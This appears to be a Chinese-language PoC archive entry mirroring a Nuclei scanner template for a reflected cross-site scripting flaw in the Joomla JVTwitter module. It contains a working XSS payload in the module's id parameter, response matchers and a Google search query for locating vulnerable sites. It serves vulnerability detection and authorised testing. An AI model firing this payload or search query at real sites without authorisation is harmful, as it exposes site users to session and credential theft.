---
title: 'joomla-jvtwitter-xss: Joomla JVTwitter - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: joomla
product: Joomla JVTwitter
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/joomla/joomla-jvtwitter-xss.yaml
biupoc_url: https://poc.biu.life/ti/l1hQk5PiXEAcKrs57cBLOqPH7eCNfoFc2w9tVSTgoWn70EQOTEsuyWcPU_GiA-BpAVJyYJ_UA-81Y8eJE7MqDr144CYin9ME2LrKrf0
references:
- https://docs.escape.tech/documentation/reference/vulnerabilities/joomla_jvtwitter_xss/
- https://cxsecurity.com/issue/WLB-2020110041
- https://docs.escape.tech/documentation/reference/vulnerabilities/joomla_jvtwitter_xss/?q=
- https://www.facebook.com/TheCybrSecNetwork/posts/joomla-jvtwitter-sql-injection-xss-vulnerabilities-penetration-testing-hybrid-sq/186834433050545/
---

# joomla-jvtwitter-xss: Joomla JVTwitter - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/l1hQk5PiXEAcKrs57cBLOqPH7eCNfoFc2w9tVSTgoWn70EQOTEsuyWcPU_GiA-BpAVJyYJ_UA-81Y8eJE7MqDr144CYin9ME2LrKrf0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Joomla JVTwitter
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The attacker can send to victim a link containing a malicious URL in an email or instant message can perform a wide variety of actions, such as stealing the victim's session token or login credentials.

## PoC

```yaml
id: joomla-jvtwitter-xss

info:
  name: Joomla JVTwitter - Cross-Site Scripting
  author: r3Y3r53
  severity: medium
  description: |
    The attacker can send to victim a link containing a malicious URL in an email or instant message can perform a wide variety of actions, such as stealing the victim's session token or login credentials.
  reference:
    - https://buaq.net/go-44433.html
    - https://cxsecurity.com/issue/WLB-2020110041
    - https://extensions.joomla.org/
  classification:
    cwe-id: CWE-79,CWE-83
  metadata:
    verified: true
    max-request: 2
    google-query: inurl:mod_jvtwitter/jvtwitter.php?id=
  tags: joomla,jvtwitter,xss,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/modules/mod_jvtwitter/jvtwitter.php?id=%22%3E%3Cimg%20src=x%20onerror=prompt(document.domain);%3E"
      - "{{BaseURL}}/modules/mod_jvtwitter/jvtwitter.php?id="

    matchers:
      - type: dsl
        dsl:
          - 'status_code_1 == 200'
          - 'contains(content_type_1, "text/html")'
          - 'contains(body_1, "><img src=x onerror=prompt(document.domain)")'
          - 'contains(body_2,"{\"rs\":\"0")'
        condition: and
# digest: 4a0a00473045022100d1872fcc2b3089c5b8ff1d9c37604248dfbdbcdd018d993f6f9b257edc01949d0220394acc8bc50f6ca68f4aa7bba64c1d7718aa5b73e18a63093d68b76fb5a0d366:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_joomla-jvtwitter-xss-joomla-jvtwitter-cross-site-scripting.yaml`](../../pocs/2025/2025_joomla-jvtwitter-xss-joomla-jvtwitter-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/joomla/joomla-jvtwitter-xss.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/joomla_jvtwitter_xss/
- https://cxsecurity.com/issue/WLB-2020110041
- https://docs.escape.tech/documentation/reference/vulnerabilities/joomla_jvtwitter_xss/?q=
- https://www.facebook.com/TheCybrSecNetwork/posts/joomla-jvtwitter-sql-injection-xss-vulnerabilities-penetration-testing-hybrid-sq/186834433050545/
